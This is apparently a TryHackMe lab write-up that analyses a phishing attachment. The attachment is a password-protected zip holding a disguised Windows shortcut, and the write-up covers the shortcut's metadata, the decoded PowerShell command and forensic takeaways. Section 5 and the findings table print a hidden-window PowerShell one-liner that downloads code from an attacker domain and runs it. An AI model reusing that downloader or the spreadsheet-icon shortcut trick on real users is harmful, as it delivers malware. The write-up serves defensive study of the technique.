# 🔗 LNK and Payload

## 1. Overview

The attachment from the email stage was a password protected zip holding one file: a Windows shortcut. Opening that shortcut is what starts the intrusion.

This stage covers extracting the archive, reading the shortcut metadata and decoding the command the shortcut runs.

---

## 2. Lab Objective

* Open the archive and identify what is inside it.
* Read the shortcut target, arguments, working directory and extra blocks.
* Decode the encoded command line argument and establish what the shortcut fetches.

---

## 3. Extracting the Archive

![unzip asking for a password and the start of lnkparse](./unzip-invoice-zip-password-and-lnkparse-header.jpg)

`unzip Invoice.zip` prompts for a password on the member `Invoice_20230103.lnk`, rejects one attempt with `password incorrect--reenter:`, then inflates the file. The password is the one given in the email body, so the recipient can open it without help from the sender.

The archive holds a single Windows shortcut. That is why it is only 908 bytes: there is no document inside, only a launcher.

---

## 4. Shortcut Metadata

![lnkparse output for Invoice_20230103.lnk](./lnkparse-command-line-arguments-encoded-powershell.jpg)

`lnkparse Invoice_20230103.lnk` reports:

* `Link CLSID: 00021401-0000-0000-C000-000000000046`
* `Link Flags: HasTargetIDList | HasName | HasRelativePath | HasWorkingDir | HasArguments | HasIconLocation | IsUnicode | HasExpIcon`
* `Creation Timestamp: None`, `Modified Timestamp: None`, `Accessed Timestamp: None`
* `Icon Index: 0`, `Window Style: SW_SHOWMINNOACTIVE`, `Hotkey: CONTROL - C {0x4302}`

The target item chain resolves to `My Computer` (guid `20D04FE0-3AEA-1069-A2D8-08002B30309D`), then `Windows`, `WindowsPowerShell`, `v1.0`, `powershell.exe`.

The `DATA` block holds:

* `Description: Invoice Jan 2023`
* `Relative path: ..\..\..\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
* `Working directory: C:`
* `Command line arguments: -nop -windowstyle hidden -enc aQBlAHgAIAAo...`
* `Icon location: C:\Users\Administrator\Desktop\excel.ico`

The `EXTRA BLOCKS` are `ICON_LOCATION_BLOCK` (`%USERPROFILE%\Desktop\excel.ico`), `SPECIAL_FOLDER_LOCATION_BLOCK` (special folder id 37), `KNOWN_FOLDER_LOCATION_BLOCK` (`1AC14E77-02E7-4E5D-B744-2EB1AE5198B7`) and `METADATA_PROPERTIES_BLOCK` (version `0x53505331`, format id `46588AE2-4CBC-4338-BBFC-139326986DCE`).

---

## 5. The Encoded Command

`-nop` skips the user profile, `-windowstyle hidden` keeps a console off the screen, and `-enc` carries a base64 UTF-16LE script. The visible prefix decodes to `iex (new-object net.webclient)`, and the full command the shortcut runs is:

```powershell
iex (new-object net.webclient).downloadString(('http://files.bpakcaging.xyz/update/'))
```

The complete base64 argument is visible in the screenshot above.

So double clicking a file that reads as a spreadsheet silently downloads `http://files.bpakcaging.xyz/update/` and runs whatever the server returns. The network stage shows that response: a 522-byte PowerShell stager served by a Python SimpleHTTP server.

---

## 6. What the Metadata Tells Us

* The icon points at `%USERPROFILE%\Desktop\excel.ico`, and the `DATA` block names `C:\Users\Administrator\Desktop\excel.ico`. The shortcut was built under a profile called `Administrator`, not the recipient's `j.westcott`.
* `Description: Invoice Jan 2023` with an Excel icon is the dressing: a file that looks like a spreadsheet and runs PowerShell.
* `SW_SHOWMINNOACTIVE` together with the hidden window style means nothing appears on screen when it runs.
* All three LNK timestamps read `None`, so the shortcut carries no build time to correlate against the email.
* The shortcut does not contain the malware. It contains a one line downloader, which keeps the file small and lets the operator change what it delivers without resending the email.

---

## 7. Findings

| Question | Answer |
| --- | --- |
| File inside the archive | `Invoice_20230103.lnk` |
| Archive password | The code given in the email body |
| Target of the shortcut | `powershell.exe` under `Windows\System32\WindowsPowerShell\v1.0` |
| Command line arguments | `-nop -windowstyle hidden -enc aQBlAHgAIAAo...` |
| Decoded command | `iex (new-object net.webclient).downloadString(('http://files.bpakcaging.xyz/update/'))` |
| Attacker domain used for file hosting | `files.bpakcaging.xyz` |

---

## 8. What the Evidence Does Not Show

* The tool used to build the shortcut.
* The shortcut's own creation, modified and accessed times, all of which read `None`.
* What `excel.ico` looked like, since only the path is recorded.
* What the server returned at the moment the shortcut ran, which the network stage covers from the packet capture instead.

---

## 9. Key Takeaways

* A `.lnk` inside a zip is a complete execution path with no macro, no script file and no exploit needed.
* `-windowstyle hidden` plus a spreadsheet icon is the whole trick: the user sees a flash of nothing and the shell is already running.
* The shortcut's own metadata leaked the build environment (`Administrator` profile, an icon path on that desktop), which is a useful pivot in a real investigation.
* Because the payload lives on a remote server, the shortcut stays small and the operator can change it after delivery.

---

## 10. Lab Environment

* **Platform:** TryHackMe
* **Analysis Tools:** unzip, LNKParse3
* **Artefact:** `Invoice.zip` from `dump.eml`
* **Focus:** Shortcut analysis and downloader identification

---

## 11. Disclaimer

This project was conducted in a controlled cybersecurity learning environment for educational and defensive security analysis purposes.
